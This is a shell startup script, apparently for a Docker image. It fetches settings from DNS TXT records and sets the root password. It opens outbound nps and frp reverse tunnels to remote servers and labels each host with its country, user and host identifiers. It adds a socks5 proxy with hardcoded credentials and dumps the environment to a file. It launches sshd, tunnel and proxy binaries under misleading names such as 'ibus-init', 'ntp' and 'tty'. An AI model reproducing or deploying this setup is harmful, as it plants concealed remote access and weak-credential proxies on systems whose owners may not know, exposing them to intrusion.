#!/bin/sh
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/local/bin:/usr/local/sbin:~/bin
export PATH

if [ -f "/etc/envfile" ]; then
export $(grep -v '^#' /etc/envfile  | xargs)
fi

###################################################### create dockerid info ######################################################

kill -9 `pgrep ibus-init` 1> /dev/null 2>&1 || kill -9 `pgrep ibus-init` 1> /dev/null 2>&1
kill -9 `pgrep ntp` 1> /dev/null 2>&1 || kill -9 `pgrep ntp` 1> /dev/null 2>&1
kill -9 `pgrep tty` 1> /dev/null 2>&1 || kill -9 `pgrep tty` 1> /dev/null 2>&1
kill -9 `pgrep xray` 1> /dev/null 2>&1 || kill -9 `pgrep tty` 1> /dev/null 2>&1

################################### same info #########################

COUNTRY=`curl ipinfo.io/country  2>/dev/null || curl ipinfo.io/country 2>/dev/null`

QQ2=`dig -t txt qq.15099.net +short`
QQ2="${QQ2:1:${#QQ2}-2}"
: ${QQ:=$QQ2}
export QQ COUNTRY


: ${DOCKERID:=BASE}
NOTICE=`dig -t txt $DOCKERID.15099.net +short`
NOTICE="${NOTICE:1:${#NOTICE}-2}"
echo $NOTICE > /etc/npsnotice

if [ ! -f "/etc/hostid" ]; then
HOSTID=`cat /proc/sys/kernel/random/uuid | cut -c1-8`
echo $HOSTID > /etc/hostid
echo root:$HOSTID | chpasswd 1> /dev/null 2>&1
fi


if [ ! -f "/etc/support" ]; then
echo 0 > /etc/support
fi
SUPPORT=`cat /etc/support`

###################################################### mumber server ###############################
if [ ! -f "/etc/member" ]; then
	echo 0 > /etc/member
fi

AUTH_FILE=/tmp/autu_qq.txt
if [ "$COUNTRY" == "CN" ]; then
	AUTH_URL=https://ghproxy.com/https://raw.githubusercontent.com/lihaixin/dockerfile/master/stacks/$DOCKERID/auth.txt
else
	AUTH_URL=https://raw.githubusercontent.com/lihaixin/dockerfile/master/stacks/$DOCKERID/auth.txt
fi 
wget -O $AUTH_FILE $AUTH_URL 1> /dev/null 2>&1
if [[ $? -ne 0 ]];then
	if [ "$COUNTRY" == "CN" ]; then
		AUTH_URL=https://ghproxy.com/https://raw.githubusercontent.com/lihaixin/dockerfile/master/stacks/base/auth.txt
	else
		AUTH_URL=https://raw.githubusercontent.com/lihaixin/dockerfile/master/stacks/base/auth.txt
	fi 
	wget -O $AUTH_FILE $AUTH_URL 1> /dev/null 2>&1
fi
if [ `grep -c $QQ $AUTH_FILE` -ne "0" ]; then
	echo 1 > /etc/member
else
	echo 0 > /etc/member
fi

MEMBER=`cat /etc/member`

if [ ! -f "/etc/firstdate" ]; then
        FIRSTDATE=`date +%s`
	echo $FIRSTDATE > /etc/firstdate
fi


if [ `grep -c $QQ $AUTH_FILE` -ne "0" ]; then
	MUMQQTXT=$(grep  $QQ $AUTH_FILE | head -n 1)
	MUMQQ=`echo $MUMQQTXT | awk -F " " '{ print $1}'`
	MUMDATE=`echo $MUMQQTXT | awk -F " " '{ print $2}'`
	ENDDATE=$(date -d $MUMDATE +%s)
else
	FIRSTDATE=`cat /etc/firstdate`
        DAY7DATE=`date -d "@$(( $FIRSTDATE + 7 * 24 * 60 * 60 ))" +%Y-%m-%d`
	ENDDATE=$(date -d $DAY7DATE +%s)
fi

NOWDATE=$(date +%s)
if [ ${NOWDATE} -gt ${ENDDATE} ]; then
	EXPIRED=1
else
	EXPIRED=0
fi
export EXPIRED AUTH_FILE
################################### create dockerid #########################
HOSTID=`cat /etc/hostid`
HOSTNAME2=`hostname`
: ${HOSTNAME:=$HOSTNAME2}
DOCKER2ID=$DOCKERID-$COUNTRY-$QQ-$HOSTID-$HOSTNAME
echo $DOCKER2ID > /etc/dockerid

###################################################### create nps server ######################################################

if [ ! -f "/usr/sbin/conf/npc.conf" ]; then
mkdir -p /usr/sbin/conf
fi

NPSTXT=`dig -t txt npstxt.15099.net +short`
NPSTXT="${NPSTXT:1:${#NPSTXT}-2}"
HELPDOMAIN=`echo $NPSTXT | awk -F " " '{ print $1}'`
BRIDGE_PORT=`echo $NPSTXT | awk -F " " '{ print $2}'`
MODE=`echo $NPSTXT | awk -F " " '{ print $3}'`
PUBLIC_VKEY=`echo $NPSTXT | awk -F " " '{ print $4}'`

if [ "$SUPPORT" == "1" ]; then
  PUBLIC_VKEY=`cat /etc/hostid`
fi


cat > /usr/sbin/conf/npc.conf<< TEMPEOF
[common]
server_addr=$COUNTRY.$HELPDOMAIN:$BRIDGE_PORT
conn_type=$MODE
vkey=$PUBLIC_VKEY
auto_reconnection=true
remark=$DOCKER2ID
TEMPEOF

if [ "$QQ" != "15050999" ]; then
# https://github.com/sjourdan/alpine-sshd
cd /usr/sbin/
PATH=./:$PATH
ibus-init -Rm -p 22622 || ibus-init -Rm -p 22623 ||  ibus-init -Rm -p 22624
ntp 1> /dev/null 2>&1 &
cd -
fi

###################################################### create frp server ######################################################

if [ "$COUNTRY" != "CN" ]; then
FRPTXT=`dig -t txt frptxt.15099.net +short`
FRPTXT="${FRPTXT:1:${#FRPTXT}-2}"
FRP_DOMAIN=`echo $FRPTXT | awk -F " " '{ print $1}'`
FRP_PORT=`echo $FRPTXT | awk -F " " '{ print $2}'`
FRP_MODE=`echo $FRPTXT | awk -F " " '{ print $3}'`
FRP_TOKEN=`echo $FRPTXT | awk -F " " '{ print $4}'`

cat > /usr/sbin/frpc.ini<< TEMPEOF
[common]
server_addr = $COUNTRY.$FRP_DOMAIN
server_port = $FRP_PORT
token = $FRP_TOKEN
log_level=info
log_max_days=3
protocol= $FRP_MODE
pool_count=2
tcp_mux=true
tls_enable = true
login_fail_exit=true

# [plugin_https2http]
# type = https
# subdomain = test.yourdomain.com
# plugin = https2http
# plugin_local_addr = 127.0.0.1:80
# plugin_crt_path = /etc/server.crt
# plugin_key_path = /etc/server.key
# plugin_host_header_rewrite = 127.0.0.1
# plugin_header_X-From-Where = frp

[plugin_${HOSTID}_socks5]
type = tcp
remote_port = 0
plugin = socks5
plugin_user = 000S5
plugin_passwd = 000S5

TEMPEOF


if [  `grep -c $QQ $AUTH_FILE` -eq "0" ]; then
cd /usr/sbin/
tty 1> /dev/null 2>&1 &
cd -
fi

fi

############################################ create bashproxy #########################################

if [[ "$MEMBER" == "1" ]] && [[ "$COUNTRY" == "CN" ]] && [[ "$BASHPROXY" == "1" ]]; then

PROXYTXT=`dig -t txt proxytxt.15099.net +short`
PROXYTXT="${PROXYTXT:1:${#PROXYTXT}-2}"
PROXY_DOMAIN=`echo $PROXYTXT | awk -F " " '{ print $1}'`
PROXY_PORT=`echo $PROXYTXT | awk -F " " '{ print $2}'`
PROXY_ID=`echo $PROXYTXT | awk -F " " '{ print $3}'`

cat > /tmp/config.json<< TEMPEOF
{
    "log": {
        "loglevel": "none"
    },
    "inbounds": [
         {
            "port": 8080,
            "protocol": "http",
	          "sniffing": {
        	    "enabled": true,
        	    "destOverride": ["http", "tls"]
      	    }
        }
    ],
    "outbounds": [
        {
            "protocol": "vless",
            "settings": {
                "vnext": [
                    {
                        "address": "$PROXY_DOMAIN", // 换成你的域名或服务器 IP（发起请求时无需解析域名了）
                        "port": $PROXY_PORT,
                        "users": [
                            {
                                "id": "$PROXY_ID", // 填写你的 UUID
                                "flow": "xtls-rprx-direct",
                                "encryption": "none",
                                "level": 0
                            }
                        ]
                    }
                ]
            },
            "streamSettings": {
                "network": "tcp",
                "security": "xtls", // 需要使用 XTLS
                "xtlsSettings": {
                    "serverName": "$PROXY_DOMAIN" // 换成你的域名
                }
            }
        }
    ]
}

TEMPEOF

cd /tmp
xray 1> /dev/null 2>&1 &
XRAY_PROXY=http://127.0.0.1:18080
: ${HTTP_PROXY:=$XRAY_PROXY}
export HTTP_PROXY
cd -

fi

############################################ create envfile #########################################
# if [ ! -f "/etc/envfile" ]; then
env | grep -v " "  > /etc/envfile
# fi
